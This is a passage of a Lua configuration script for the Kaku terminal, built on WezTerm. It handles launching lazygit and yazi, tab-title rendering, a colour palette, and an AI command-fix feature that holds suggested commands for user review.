    show_remote_files_toast(window, "Mount failed: " .. mount_or_err, 6000)
    return
  end

  local open_path = remote_open_path(mount_or_err, pane_cwd(pane))
  local open_ok, open_err = pcall(function()
    window:perform_action(
      wezterm.action.SpawnCommandInNewTab({
        domain = "DefaultDomain",
        cwd = open_path,
        args = { yazi_cmd, open_path },
      }),
      pane
    )
  end)
  if not open_ok then
    show_remote_files_toast(window, "Failed to open Yazi: " .. trim_surrounding_whitespace(tostring(open_err or "")), 5000)
  end
end

local function maybe_show_lazygit_hint(window, pane)
  if now_secs() < tool_probes.hint_warmup_until_secs then
    return
  end

  pane = resolve_active_pane(window, pane)

  local path = pane_cwd(pane)
  if path == "" then
    return
  end

  local repo_root, has_changes = git_repo_context(path)
  if not repo_root then
    return
  end

  if pane_is_lazygit(pane) then
    mark_repo_lazygit_used(repo_root)
    return
  end

  local flags = get_lazygit_repo_flags(repo_root)
  if flags.hinted or flags.used or not has_changes then
    return
  end

  if not is_lazygit_installed() then
    return
  end

  show_lazygit_toast(window, pane, "kaku-toast-try-lazygit")
  mark_repo_lazygit_hinted(repo_root)
end

local function schedule_lazygit_hint_probe(window, pane)
  local active_pane = resolve_active_pane(window, pane)
  if not active_pane then
    return
  end

  local pane_id_ok, pane_id_value = pcall(function()
    return active_pane:pane_id()
  end)
  if not pane_id_ok or not pane_id_value then
    return
  end

  local pane_id = tostring(pane_id_value)
  local state = tool_probes.hint_state_by_pane[pane_id] or {}
  tool_probes.hint_state_by_pane[pane_id] = state

  if state.scheduled then
    return
  end

  local now = now_secs()
  if state.last_scheduled_at and (now - state.last_scheduled_at) < tool_probes.hint_schedule_cooldown_secs then
    return
  end

  state.scheduled = true
  state.last_scheduled_at = now

  local delay = math.max(0, tool_probes.hint_warmup_until_secs - now)
  wezterm.time.call_after(delay, function()
    state.scheduled = false
    pcall(function()
      maybe_show_lazygit_hint(window, active_pane)
    end)
  end)
end

-- Cmd+Shift+G and Cmd+Shift+Y type their command into the pane, which only
-- works when a shell reads it: at a prompt, or through a terminal that hands
-- input on to one (ssh, tmux, Herdr). Typing keeps the shell's own cwd and
-- reaches remote and nested shells. Any other foreground program, such as
-- Codex, Claude Code or vim, would take the text as its own input (#602), so
-- the tool opens in a new tab instead, and closing that tab returns to the
-- tab it came from. One table keeps the top-level chunk under 200 locals.
local tool_launcher = { tabs = {} }

function tool_launcher.types_into(pane)
  if is_shell_foreground(pane) or resolve_remote_target_from_pane(pane) then
    return true
  end
  local name = (basename(pane_foreground_process_name(pane):lower()) or ""):gsub("^%-", "")
  local forwarders = {
    ssh = true, mosh = true, ["mosh-client"] = true, et = true,
    tmux = true, screen = true, zellij = true, herdr = true,
  }
  return forwarders[name] == true
end

function tool_launcher.spawn(window, pane, args)
  local cwd = pane_cwd(pane)
  local mux_window = window:mux_window()
  local source_tab_id = window:active_tab():tab_id()
  local tab = mux_window:spawn_tab({
    domain = "DefaultDomain",
    cwd = cwd ~= "" and cwd or nil,
    args = args,
  })
  tool_launcher.tabs[tab:tab_id()] = {
    source = source_tab_id,
    window = mux_window:window_id(),
  }
  tab:activate()
end

function tool_launcher.restore(window)
  if next(tool_launcher.tabs) == nil then
    return
  end
  local mux_window = window:mux_window()
  local window_id = mux_window:window_id()
  local tabs = {}
  for _, tab in ipairs(mux_window:tabs()) do
    tabs[tab:tab_id()] = tab
  end
  for tab_id, origin in pairs(tool_launcher.tabs) do
    if origin.window == window_id and not tabs[tab_id] then
      if tabs[origin.source] then
        tabs[origin.source]:activate()
      end
      tool_launcher.tabs[tab_id] = nil
    end
  end
end

local function launch_lazygit(window, pane)
  pane = resolve_active_pane(window, pane)
  if not pane then
    show_lazygit_toast(window, pane, "kaku-toast-lazygit-no-pane")
    return
  end

  local lazygit_cmd = resolve_lazygit_command()
  if not lazygit_cmd then
    show_lazygit_toast(window, pane, "kaku-toast-lazygit-missing")
    return
  end

  local ok = pcall(function()
    if not tool_launcher.types_into(pane) then
      tool_launcher.spawn(window, pane, { lazygit_cmd })
      return
    end
    -- Send Ctrl+U first to clear any partially typed input at the prompt,
    -- preventing the command from being appended to existing line content.
    window:perform_action(
      wezterm.action.SendString("\x15" .. lazygit_cmd .. "\r"),
      pane
    )
  end)
  if not ok then
    show_lazygit_toast(window, pane, "kaku-toast-lazygit-dispatch-failed")
    return
  end
  -- The shell that receives this input owns the real working directory. In a
  -- nested terminal (for example Herdr or tmux), Kaku's outer pane cwd can be
  -- stale, so do not preflight Git here. Lazygit reports a non-repository
  -- directory itself after the current shell resolves the command.
end

local function launch_yazi(window, pane)
  pane = resolve_active_pane(window, pane)
  if not pane then
    show_yazi_toast(window, pane, "kaku-toast-yazi-no-pane")
    return
  end

  local remote_target = resolve_remote_target_from_pane(pane)
  local yazi_cmd = nil
  local send_command = "\x15type y >/dev/null 2>&1 && y || yazi\r"
  if not remote_target then
    sync_managed_yazi_theme(window)

    yazi_cmd = resolve_yazi_command()
    if not yazi_cmd then
      show_yazi_toast(window, pane, "kaku-toast-yazi-missing")
      return
    end

    send_command = "\x15type y >/dev/null 2>&1 && y || " .. yazi_cmd .. "\r"
  end

  -- A remote pane always types, so the new-tab path has a local yazi_cmd.
  local typed = tool_launcher.types_into(pane)
  if typed then
    local dims = window:get_dimensions()
    update_window_config(window, dims.is_full_screen, pane)
  end

  local ok = pcall(function()
    if not typed then
      tool_launcher.spawn(window, pane, { yazi_cmd })
      return
    end
    -- Prefer the shell wrapper `y` for cwd sync. Remote panes must not receive
    -- a locally resolved absolute yazi path.
    window:perform_action(
      wezterm.action.SendString(send_command),
      pane
    )
  end)
  if not ok then
    show_yazi_toast(window, pane, "kaku-toast-yazi-dispatch-failed")
  end
end

local function evict_stale_cache(live_pane_ids)
  for pane_id in pairs(active_tab_cwd_cache) do
    if not live_pane_ids[pane_id] then
      active_tab_cwd_cache[pane_id] = nil
    end
  end
end

local function pane_path_parts(pane)
  if not pane then
    return '', ''
  end
  local path = extract_path_from_cwd(pane.current_working_dir)
  if path == '' then
    return '', ''
  end
  local current = basename(path) or path
  local parent_path = path:match('(.+)/[^/]+$') or ''
  local parent = basename(parent_path) or parent_path
  return parent, current
end

local function tab_path_parts(tab)
  local pane = tab.active_pane
  if not pane then
    return '', ''
  end

  local source_cwd = pane.current_working_dir
  local source_path = extract_path_from_cwd(source_cwd)
  local path = source_path

  if tab.is_active then
    local pane_id = tostring(pane.pane_id)
    local now = now_secs()
    local runtime_cwd_ready = now >= runtime_cwd_warmup_until_secs
    local cached = active_tab_cwd_cache[pane_id]
    local should_refresh = (not cached)
      or path == ''
      or source_path ~= cached.source_path
      or (now - cached.updated_at) >= active_tab_cwd_refresh_interval

    if should_refresh then
      local ok, runtime_cwd = pcall(function()
        if not runtime_cwd_ready then
          return nil
        end
        return pane:get_current_working_dir()
      end)
      if ok and runtime_cwd then
        local runtime_path = extract_path_from_cwd(runtime_cwd)
        if runtime_path ~= '' then
          path = runtime_path
        end
      end

      active_tab_cwd_cache[pane_id] = {
        path = path,
        source_path = source_path,
        updated_at = now,
      }
    elseif cached and cached.path ~= '' then
      path = cached.path
    end
  elseif path == '' and now_secs() >= runtime_cwd_warmup_until_secs then
    local ok, runtime_cwd = pcall(function()
      return pane:get_current_working_dir()
    end)
    if ok and runtime_cwd then
      path = extract_path_from_cwd(runtime_cwd)
    end
  end

  if path == '' then
    return '', ''
  end

  local current = basename(path) or path
  local parent_path = path:match('(.+)/[^/]+$') or ''
  local parent = basename(parent_path) or parent_path
  return parent, current
end

-- ===== Kaku Palette =====
-- Highlight hues sit between Aura's vivid defaults and Aura "Soft":
-- a third of the way back toward vivid, so colors stay punchy but not
-- fluorescent on a #15141b background. Foreground white is dimmed by
-- ~10% from Aura's #edecee for lower glare without losing legibility.
local KAKU = {
  BLACK = '#15141b',
  -- Render ANSI black foregrounds as light text in Kaku Dark. ANSI black
  -- backgrounds are mapped back to BLACK in color_overrides below.
  ANSI_BLACK = '#c8c6cc',
  WHITE = '#d5d4d6',
  GRAY = '#6d6d6d',
  PURPLE = '#8e6ad9',
  -- Use rgba() here because config::RgbaColor does not accept #RRGGBBAA.
  PURPLE_FADING = 'rgba(142,106,217,0.55)',
  SURFACE = '#1f1d28',
  SURFACE_ACTIVE = '#29263c',
  -- Pure Black: a pure black ground, its raised surfaces kept at Kaku
  -- Dark's lightness steps above the ground (about 5 and 10 L*).
  PURE_BLACK = '#000000',
  PURE_SURFACE = '#111017',
  PURE_SURFACE_ACTIVE = '#1c1a24',
  -- Pure White: Kaku Light on a pure white ground with neutral surfaces.
  PURE_WHITE = '#FFFFFF',
  PURE_WHITE_INACTIVE_BG = '#F7F7F7',
  PURE_WHITE_SURFACE = '#F2F2F2',
  PURE_WHITE_SURFACE_ACTIVE = '#E5E5E5',
  PURE_WHITE_BORDER = '#E5E5E5',
  PURE_WHITE_INACTIVE_BORDER = '#EBEBEB',
  PURE_WHITE_SPLIT = '#DCDCDC',
  PURE_WHITE_SCROLLBAR = '#C8C8C8',
  GREEN = '#58d8ad',
  ORANGE = '#daae76',
  PINK = '#d383da',
  BLUE = '#68afda',
  BRIGHT_BLUE = '#90c9e6',
  RED = '#d85d5d',
}

local _last_pane_state_evict_secs = 0

local function evict_stale_pane_state(live_pane_ids)
  for pane_id in pairs(ai_fix_state_by_pane) do
    if not live_pane_ids[pane_id] then
      ai_fix_state_by_pane[pane_id] = nil
    end
  end
  for pane_id in pairs(trusted_ai_last_command_by_pane) do
    if not live_pane_ids[pane_id] then
      trusted_ai_last_command_by_pane[pane_id] = nil
    end
  end
  for pane_id in pairs(ai_generate_state_by_pane) do
    if not live_pane_ids[pane_id] then
      ai_generate_state_by_pane[pane_id] = nil
    end
  end
end

local function tab_pane_keys(tab)
  local keys = {}
  if not tab then
    return keys
  end

  if type(tab.panes) == 'table' then
    for _, pane in ipairs(tab.panes) do
      if pane and pane.pane_id then
        keys[#keys + 1] = tostring(pane.pane_id)
      end
    end
  end

  if #keys == 0 and tab.active_pane and tab.active_pane.pane_id then
    keys[1] = tostring(tab.active_pane.pane_id)
  end

  return keys
end

local function tab_display_title(tab, effective_config)
  local active_pane = tab and tab.active_pane or nil
  local text = tab and tab.tab_title or ''

  if text == '' and active_pane and effective_config and effective_config.tab_title_use_pane_title then
    local pane_title = active_pane.title or ''
    -- 'kaku' is the terminal's default title, not one an application set.
    if pane_title ~= 'kaku' then
      text = pane_title
    end
  end

  if text == '' then
    local show_process = effective_config and effective_config.tab_title_show_foreground_process == true
    local process_title = show_process and active_pane and kaku_foreground_process_title(active_pane) or nil
    local path_title = ''
    if tab then
      local parent, current = tab_path_parts(tab)
      local basename_only = effective_config and effective_config.tab_title_show_basename_only
      path_title = current
      if not basename_only and parent ~= '' and current ~= '' then
        path_title = parent .. '/' .. current
      end
    end
    text = kaku_context_process_title(path_title, process_title) or ''
  end

  if text == '' and active_pane then
    text = resolve_remote_target_from_pane(active_pane) or ''
  end
  if text == '' and active_pane then
    text = active_pane.title or ''
  end
  if text == '' then
    text = 'no cwd'
  end

  return text, active_pane
end

wezterm.on('format-tab-title', function(tab, tabs, panes, effective_config, hover, max_width)
  -- Evict stale cache only on the first tab to avoid O(n²) across the render cycle
  if tab.tab_index == 0 then
    local live_pane_ids = {}
    for _, t in ipairs(tabs) do
      for _, pane_key in ipairs(tab_pane_keys(t)) do
        live_pane_ids[pane_key] = true
      end
    end
    evict_stale_cache(live_pane_ids)
    local now = now_secs()
    if now - _last_pane_state_evict_secs >= 5 then
      evict_stale_pane_state(live_pane_ids)
      _last_pane_state_evict_secs = now
    end
  end

  local tab_bar_colors = effective_config.resolved_palette.tab_bar
  local has_bell = tab.has_unread_bell == true
  local tab_status = tab.status or 'none'

  -- Kaku Light and Pure White grounds.
  local tab_bg = tostring(tab_bar_colors and tab_bar_colors.background or ''):lower()
  local is_light = tab_bg == '#fffcf0' or tab_bg == '#ffffff'
  local attention_dot_color = is_light and '#AD8301' or KAKU.ORANGE
  -- Only attention gets a dot; a running state would need someone to keep
  -- feeding the terminal progress events to stay honest.
  local status_dot = tab_status == 'attention'
    or (has_bell and effective_config.bell_tab_indicator ~= false)
  local status_dot_color = attention_dot_color

  local fg_active = KAKU.WHITE
  local fg_inactive_pane = KAKU.GRAY
  if tab_bar_colors then
    local entry = tab.is_active and tab_bar_colors.active_tab
      or (hover and (tab_bar_colors.inactive_tab_hover or tab_bar_colors.inactive_tab))
      or tab_bar_colors.inactive_tab
    if entry and entry.fg_color then
      fg_active = entry.fg_color
    end
  end
  if not tab.is_active and not hover then
    fg_active = KAKU.GRAY
  end

  -- Collect panes for this tab, sorted by pane_id for stable order
  local own_panes = {}
  if type(tab.panes) == 'table' then
    for _, p in ipairs(tab.panes) do
      own_panes[#own_panes + 1] = p
    end
    table.sort(own_panes, function(a, b) return a.pane_id < b.pane_id end)
  end

  -- Multi-pane path: render each pane's cwd, active segment highlighted
  local app_pane_title = tab.active_pane and tab.active_pane.title or ''
  local shows_app_title = effective_config and effective_config.tab_title_use_pane_title
    and app_pane_title ~= '' and app_pane_title ~= 'kaku'
  if #own_panes > 1 and tab.tab_title == '' and not shows_app_title then
    local basename_only = effective_config and effective_config.tab_title_show_basename_only
    local show_process = effective_config and effective_config.tab_title_show_foreground_process == true
    local pane_titles = {}
    for _, p in ipairs(own_panes) do
      local parent, current = pane_path_parts(p)
      local full_text = current
      if not basename_only and parent ~= '' and current ~= '' then
        full_text = parent .. '/' .. current
      end
      local short_text = current
      local process_title = show_process and kaku_foreground_process_title(p) or nil
      if process_title then
        full_text = kaku_context_process_title(full_text, process_title) or ''
        short_text = kaku_context_process_title(short_text, process_title) or ''
      end
      if full_text == '' then
        full_text = resolve_remote_target_from_pane(p) or p.title or '?'
      end
      if short_text == '' then
        short_text = full_text
      end
      pane_titles[#pane_titles + 1] = { full = full_text, short = short_text, active = p.is_active }
    end

    -- Merge panes whose chosen text is identical into one segment
    local function dedupe_segments(key)
      local merged, seg_index = {}, {}
      for _, entry in ipairs(pane_titles) do
        local seg_text = entry[key]
        local idx = seg_index[seg_text]
        if idx then
          if entry.active then
            merged[idx].active = true
          end
        else
          merged[#merged + 1] = { text = seg_text, active = entry.active }
          seg_index[seg_text] = #merged
        end
      end
      return merged
    end

    local sep = '\u{2219}'  -- U+2219 bullet operator, separates panes
    local sep_width = wezterm.column_width(sep)

    -- Fit segments into the tab's width budget; anything wider is
    -- hard-clipped mid-segment by the renderer, taking the trailing
    -- bell slot with it. Reserve the leading space, the tab index, the
    -- trailing slot, and the rendered separator width between segments.
    local function segments_width(segs)
      local w = (#segs - 1) * sep_width
      for _, seg in ipairs(segs) do
        w = w + wezterm.column_width(seg.text)
      end
      return w
    end

    local total_limit = math.max(1, max_width or 32)
    local leading = total_limit >= 2 and ' ' or ''
    local title_limit = math.max(0, total_limit - wezterm.column_width(leading) - 1)

    -- This branch draws the tab index as well, and the index is charged
    -- against the same title budget the single-pane path truncates to.
    -- Drop it instead of clipping it when the tab is too narrow to afford
    -- it, so the segments are never laid out as if it were free.
    local index_prefix = ''
    if effective_config.show_tab_index_in_tab_bar then
      local tab_index = effective_config.tab_and_split_indices_are_zero_based and tab.tab_index or (tab.tab_index + 1)
      local index = tab_index .. ':'
      if wezterm.column_width(index) <= title_limit then
        index_prefix = index
      end
    end

    local budget = math.max(0, title_limit - wezterm.column_width(index_prefix))
    local segments = dedupe_segments('full')
    if segments_width(segments) > budget then
      -- Degrade to basename-only segments before cutting anything
      segments = dedupe_segments('short')
    end

    -- When the tab is too narrow to give every segment one cell plus
    -- separators, keep the active pane only. The hover title still exposes
    -- the full context without sacrificing the trailing bell slot.
    local minimum_width = #segments + math.max(0, #segments - 1) * sep_width
    if minimum_width > budget then
      local selected = segments[1]
      for _, seg in ipairs(segments) do
        if seg.active then
          selected = seg
          break
        end
      end
      segments = budget > 0 and { selected } or {}
    end

    local avail = budget - math.max(0, #segments - 1) * sep_width
    local widths, need = {}, 0
    for i, seg in ipairs(segments) do
      widths[i] = wezterm.column_width(seg.text)
      need = need + widths[i]
    end
    if need > avail then
      -- Fair-share truncation: segments under their share keep their
      -- natural width, the freed columns go to the longer ones.
      local remaining, pending, pending_count = avail, {}, #segments
      for i = 1, #segments do
        pending[i] = true
      end
      local locked = true
      while locked and pending_count > 0 do
        locked = false
        local share = math.floor(remaining / pending_count)
        for i = 1, #segments do
          if pending[i] and widths[i] <= share then
            pending[i] = nil
            pending_count = pending_count - 1
            remaining = remaining - widths[i]
            locked = true
          end
        end
      end
      if pending_count > 0 then
        local share = math.max(1, math.floor(remaining / pending_count))
        for i = 1, #segments do
          if pending[i] then
            if share == 1 then
              segments[i].text = '\u{2026}'
            else
              segments[i].text = wezterm.truncate_right(segments[i].text, share - 1) .. '\u{2026}'
            end
          end
        end
      end
    end

    -- Build FormatItem sequence
    local items = {}
    if leading ~= '' or index_prefix ~= '' then
      items[#items + 1] = { Attribute = { Intensity = tab.is_active and 'Bold' or 'Normal' } }
      items[#items + 1] = { Foreground = { Color = fg_active } }
      items[#items + 1] = { Text = leading .. index_prefix }
    end
    for i, seg in ipairs(segments) do
      if seg.active then
        items[#items + 1] = { Attribute = { Intensity = 'Bold' } }
        items[#items + 1] = { Foreground = { Color = fg_active } }
      else
        items[#items + 1] = { Attribute = { Intensity = 'Normal' } }
        items[#items + 1] = { Foreground = { Color = fg_inactive_pane } }
      end
      items[#items + 1] = { Text = seg.text }
      if i < #segments then
        items[#items + 1] = { Attribute = { Intensity = 'Normal' } }
        items[#items + 1] = { Foreground = { Color = fg_inactive_pane } }
        items[#items + 1] = { Text = sep }
      end
    end

    -- One stable trailing cell: attention wins over running, idle stays blank.
    items[#items + 1] = { Foreground = { Color = status_dot and status_dot_color or fg_active } }
    items[#items + 1] = { Text = status_dot and '\u{2022}' or ' ' }

    return items
  end

  -- Single-pane path (original logic)
  local text, active_pane = tab_display_title(tab, effective_config)
  if active_pane and active_pane.is_zoomed then
    text = text .. ' [Z]'
  end

  -- Handle config.show_tab_index_in_tab_bar
  if effective_config.show_tab_index_in_tab_bar then
    local tab_index = effective_config.tab_and_split_indices_are_zero_based and tab.tab_index or (tab.tab_index + 1)
    text = tab_index .. ":" .. text
  end

  -- Truncate on our terms with an ellipsis; the renderer would otherwise
  -- hard-clip mid-word and swallow the trailing bell slot.
  local total_limit = math.max(1, max_width or 32)
  local leading = total_limit >= 2 and ' ' or ''
  local title_limit = math.max(0, total_limit - wezterm.column_width(leading) - 1)
  if wezterm.column_width(text) > title_limit then
    if title_limit == 0 then
      text = ''
    elseif title_limit == 1 then
      text = '\u{2026}'
    else
      text = wezterm.truncate_right(text, title_limit - 1) .. '\u{2026}'
    end
  end

  local intensity = tab.is_active and 'Bold' or 'Normal'

  -- The status dot replaces the trailing space without changing tab width.
  return {
    { Attribute = { Intensity = intensity } },
    { Foreground = { Color = fg_active } },
    { Text = leading .. text },
    { Foreground = { Color = status_dot and status_dot_color or fg_active } },
    { Text = status_dot and '\u{2022}' or ' ' },
  }
end)

wezterm.on('format-window-title', function(tab, pane, tabs, _, effective_config)
  local active_tab = tab
  if not active_tab and type(tabs) == 'table' then
    for _, candidate in ipairs(tabs) do
      if candidate.is_active then
        active_tab = candidate
        break
      end
    end
  end

  local text = ''
  local active_pane = pane or (active_tab and active_tab.active_pane) or nil
  if active_tab then
    text, active_pane = tab_display_title(active_tab, effective_config)
  elseif active_pane then
    text = active_pane.title or ''
  end

  if text == '' then
    text = 'no cwd'
  end
  if active_pane and active_pane.is_zoomed and not text:match(' %[Z%]$') then
    text = text .. ' [Z]'
  end

  local tab_count = type(tabs) == 'table' and #tabs or 0
  if tab_count > 1 and active_tab and active_tab.tab_index ~= nil then
    return string.format('[%d/%d] %s', active_tab.tab_index + 1, tab_count, text)
  end

  if effective_config and effective_config.hide_tab_bar_if_only_one_tab and tab_count <= 1 then
    return text
  end

  return text
end)

wezterm.on('window-resized', function(window, _)
  local dims = window:get_dimensions()
  local active_pane = nil
  local ok_tab, tab = pcall(function()
    return window:active_tab()
  end)
  if ok_tab and tab then
    local ok_pane, pane = pcall(function()
      return tab:active_pane()
    end)
    if ok_pane then
      active_pane = pane
    end
  end
  update_window_config(window, dims.is_full_screen, active_pane)
end)

wezterm.on('kaku-launch-lazygit', function(window, pane)
  launch_lazygit(window, pane)
end)

wezterm.on('kaku-launch-yazi', function(window, pane)
  launch_yazi(window, pane)
end)

wezterm.on('kaku-open-remote-files', function(window, pane)
  open_remote_files(window, pane)
end)

wezterm.on('kaku-ai-apply-last-fix', function(window, pane)
  -- Notices go to a toast: text written into the pane lands under the prompt
  -- the shell is still editing and moves the cursor it is counting on.
  local function toast(event)
    pcall(function()
      window:perform_action(wezterm.action.EmitEvent(event), pane)
    end)
  end

  pane = resolve_active_pane(window, pane)
  if not pane then
    toast("kaku-toast-ai-no-pane")
    return
  end

  local pane_id_ok, pane_id_value = pcall(function()
    return pane:pane_id()
  end)
  if not pane_id_ok or not pane_id_value then
    toast("kaku-toast-ai-no-pane")
    return
  end

  local pane_state = ai_fix_state_by_pane[tostring(pane_id_value)]
  local suggestion = pane_state and pane_state.suggestion or nil
  local command = suggestion and sanitize_suggested_command(suggestion.command or "") or ""
  if command == "" then
    toast("kaku-toast-ai-no-suggestion")
    return
  end

  if ai_command_injection_risk(command) then
    toast("kaku-toast-ai-blocked")
    return
  end

  -- Only a command Kaku Assistant would run without asking runs on the spot;
  -- anything that can write, install, push or kill waits for the user's Enter.
  -- Without the GUI judgement (an older binary), nothing runs unreviewed.
  local needs_review = true
  pcall(function()
    local judge = wezterm.gui and wezterm.gui.shell_command_needs_review
    if judge then
      needs_review = judge(command, pane_cwd(pane)) ~= false
    end
  end)

  local sent_ok = pcall(function()
    pane:send_text("\x15" .. command .. (needs_review and "" or "\n"))
  end)
  if not sent_ok then
    toast("kaku-toast-ai-send-failed")
    return
  end

  if needs_review then
    toast(is_dangerous_command(command) and "kaku-toast-ai-dangerous" or "kaku-toast-ai-review")
  end
end)

wezterm.on('user-var-changed', function(window, pane, name, value)
  ai_debug_log("user-var-changed name=" .. tostring(name) .. " value=" .. tostring(value))
  if name == "kaku_last_cmd" then
    if not pane then
      return
    end

    local pane_id_ok, pane_id_value = pcall(function()
      return pane:pane_id()
    end)
    if not pane_id_ok or not pane_id_value then
      return
    end

    local pane_id = tostring(pane_id_value)
    trusted_ai_last_command_by_pane[pane_id] = trim_surrounding_whitespace(value or "")
    local pane_state = ai_fix_state_by_pane[pane_id]
    if not pane_state or not pane_state.inflight then
      return
    end

    pane_state.inflight = false
    pane_state.pending_job_id = nil
    clear_ai_fix_suggestion_state(pane_state)
    ai_debug_log("user-var-changed cancelled inflight ai fix pane_id=" .. pane_id)
    return
  end

  if name == "kaku_user_typing" then
    if not pane then
      return
    end

    local pane_id_ok, pane_id_value = pcall(function()
      return pane:pane_id()
    end)
    if not pane_id_ok or not pane_id_value then
      return
    end

    local pane_id = tostring(pane_id_value)
    local cancelled_any = false

    local fix_state = ai_fix_state_by_pane[pane_id]
    if fix_state and fix_state.inflight then
      fix_state.inflight = false
      fix_state.pending_job_id = nil
      clear_ai_fix_suggestion_state(fix_state)
      clear_ai_progress_toast(window, pane)
      ai_debug_log("user-var-changed user typing cancelled ai fix pane_id=" .. pane_id)
      cancelled_any = true
    end

    local gen_state = ai_generate_state_by_pane[pane_id]
    if gen_state and gen_state.inflight then
      gen_state.inflight = false
      gen_state.pending_job_id = nil
      ctrl_ai_generate_spinner(pane, gen_state, true)
      ai_debug_log("user-var-changed user typing cancelled ai generate pane_id=" .. pane_id)
      cancelled_any = true
    end

    if not cancelled_any then
      return
    end
    return
  end

  if name ~= "kaku_last_exit_code" then
    return
  end
  if not pane then
    ai_debug_log("user-var-changed ignored no pane")
    return
  end

  local exit_code = tonumber(value)
  if not exit_code then
    ai_debug_log("user-var-changed ignored invalid exit_code")
    return
  end
  -- 0=success, 129=SIGHUP, 130=Ctrl+C/SIGINT, 131=Ctrl+\/SIGQUIT, 133=SIGTRAP,
  -- 137=SIGKILL, 138=SIGUSR1, 140=SIGUSR2, 141=SIGPIPE, 143=SIGTERM, 148=Ctrl+Z/SIGTSTP
  local ignored_exit_codes = { [0]=true, [129]=true, [130]=true, [131]=true, [133]=true,
                                [137]=true, [138]=true, [140]=true, [141]=true, [143]=true, [148]=true }
  if ignored_exit_codes[exit_code] then
    ai_debug_log("user-var-changed ignored exit_code=" .. tostring(exit_code))
    return
  end

  local pane_id_ok, pane_id_value = pcall(function()
    return pane:pane_id()
  end)
  if not pane_id_ok or not pane_id_value then
    ai_debug_log("user-var-changed ignored pane_id unavailable")
    return
  end
  local pane_id = tostring(pane_id_value)
  local pane_state = ai_fix_state_by_pane[pane_id] or {}
  ai_fix_state_by_pane[pane_id] = pane_state

  local gen_state = ai_generate_state_by_pane[pane_id]
  if pane_state.inflight or (gen_state and gen_state.inflight) then
    ai_debug_log("user-var-changed skipped inflight pane_id=" .. pane_id)
    return
  end

  local failed_command = trusted_ai_last_command_by_pane[pane_id] or ""
  if failed_command == "" then
    ai_debug_log("user-var-changed ignored missing kaku_last_cmd")
    return
  end
  refresh_ai_fix_settings()
  if should_skip_ai_fix_for_failed_command(failed_command, exit_code) then
    ai_debug_log("user-var-changed skipped by non-error command policy")
    return
  end
  ai_debug_log("user-var-changed failed_command=" .. failed_command .. " exit=" .. tostring(exit_code))

  local signature = failed_command .. "\0" .. tostring(exit_code)
  local now = now_secs()
  if pane_state.last_signature == signature and (now - (pane_state.last_seen_at or 0)) <= 1 then
    ai_debug_log("user-var-changed skipped duplicate signature")
    return
  end
  pane_state.last_signature = signature
  pane_state.last_seen_at = now

  clear_ai_fix_suggestion_state(pane_state)
  pane_state.failed_command = failed_command
  pane_state.exit_code = exit_code

  if not ai_fix_enabled then
    ai_debug_log("user-var-changed ai_fix disabled after refresh")
    return
  end

  -- Skip AI fix if foreground process is not a shell.
  -- This prevents injecting input into interactive programs like claude, vim, ssh.
  if not is_shell_foreground(pane) then
    ai_debug_log("user-var-changed skipped non-shell foreground process")
    return
  end

  pane_state.inflight = true
  pane_state.pending_job_id = nil
  pane_state.cursor, pane_state.cursor_polls = nil, 0
  pcall(function()
    window:perform_action(wezterm.action.EmitEvent("kaku-toast-ai-analyzing"), pane)
  end)

  local cwd = pane_cwd(pane)
  local git_branch = detect_git_branch(cwd)
  -- Only this command's own output: the last 50 rows also carry whatever the
  -- commands before it printed, such as a `cat .env`. With OSC 133 marks the
  -- terminal knows where this command began, so a command that printed
  -- nothing sends nothing; without marks the recent rows are all there is.
  local terminal_output = nil
  pcall(function()
    local zone, marked = pane:get_last_command_output_zone()
    if not marked then
      return
    end
    terminal_output = zone and (pane:get_text_from_semantic_zone(zone) or "") or ""
  end)
  if terminal_output == nil then
    terminal_output = ""
    pcall(function()
      terminal_output = pane:get_lines_as_text(50) or ""
    end)
  end
  local ok, err = request_ai_fix_async(window, pane, pane_id, failed_command, exit_code, cwd, git_branch, terminal_output)
  if not ok then
    pane_state.inflight = false
    pane_state.pending_job_id = nil
    clear_ai_fix_suggestion_state(pane_state)
    ai_debug_log("user-var-changed ai request start failed err=" .. tostring(err))
    clear_ai_progress_toast(window, pane)
  end
end)

wezterm.on('user-var-changed', function(window, pane, name, value)
  if name ~= "kaku_ai_query" then
    return
  end
  if not pane then
    return
  end

  local raw = trim_surrounding_whitespace(value or "")
  if raw == "" then
    return
  end

  -- The shell-integration widgets prepend "[mode:auto|explain|candidates] "
  -- so we know whether the user typed '#', '#?', or '##'.
  local mode, query = raw:match("^%[mode:(%w+)%]%s*(.*)$")
  if not mode then
    mode = "auto"
    query = raw
  end
  if query == "" then
    return
  end

  local pane_id_ok, pane_id_value = pcall(function()
    return pane:pane_id()
  end)
  if not pane_id_ok or not pane_id_value then
    return
  end
  local pane_id = tostring(pane_id_value)

  local pane_state = ai_generate_state_by_pane[pane_id] or {}
  ai_generate_state_by_pane[pane_id] = pane_state

  local fix_state = ai_fix_state_by_pane[pane_id]
  local stale_deadline = ai_fix_poll_deadline_secs + 10
  if pane_state.inflight then
    if pane_state.inflight_since and (now_secs() - pane_state.inflight_since) > stale_deadline then
      ai_debug_log("ai_generate reset stale inflight pane_id=" .. pane_id)
      pane_state.inflight = false
      pane_state.pending_job_id = nil
    else
      ai_debug_log("ai_generate skipped inflight pane_id=" .. pane_id)
      return
    end
  end
  if fix_state and fix_state.inflight then
    ai_debug_log("ai_generate skipped fix inflight pane_id=" .. pane_id)
    return
  end

  refresh_ai_fix_settings()
  if not ai_fix_enabled then
    return
  end
  if not is_shell_foreground(pane) then
    ai_debug_log("ai_generate skipped non-shell foreground pane_id=" .. pane_id)
    return
  end

  pane_state.inflight = true
  pane_state.inflight_since = now_secs()
  pane_state.pending_job_id = nil
  pane_state.spinner_frame = 0
  pane_state.cursor, pane_state.cursor_polls = nil, 0
  pane_state.spinner_line_active = false

  local cwd = pane_cwd(pane)
  local git_branch = detect_git_branch(cwd)
  local terminal_output = ""
  pcall(function()
    terminal_output = pane:get_lines_as_text(30) or ""
  end)
  local ok, err = request_ai_generate_async(window, pane, pane_id, query, cwd, git_branch, terminal_output, mode)
  if not ok then
    pane_state.inflight = false
    pane_state.pending_job_id = nil
    ai_debug_log("ai_generate request start failed err=" .. tostring(err))
    safe_send_clear(pane)
    inject_ai_status_and_finalize(pane, "Could not generate command right now.")
  else
    ctrl_ai_generate_spinner(pane, pane_state, false)
  end
end)

wezterm.on('update-right-status', function(window, pane)
  tool_launcher.restore(window)
  pane = resolve_active_pane(window, pane)
  if should_remember_last_cwd() then
    local ok, cwd = pcall(function() return pane:get_current_working_dir() end)
    if ok and cwd then
      local is_local = kaku_remote_cwd_host(cwd) == ''
      if is_local then
        save_last_cwd(extract_path_from_cwd(cwd))
      end
    end
  end
